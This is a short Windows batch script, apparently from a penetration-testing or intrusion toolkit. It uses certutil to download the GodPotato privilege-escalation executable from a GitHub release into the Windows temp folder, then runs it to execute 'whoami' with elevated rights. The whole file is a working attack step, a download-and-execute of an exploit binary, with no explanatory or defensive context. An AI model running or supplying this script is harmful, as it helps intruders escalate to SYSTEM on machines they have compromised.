@echo off
certutil -urlcache -split -f https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe c:\windows\temp\gp.exe
c:\windows\temp\gp.exe -cmd "cmd /c whoami"
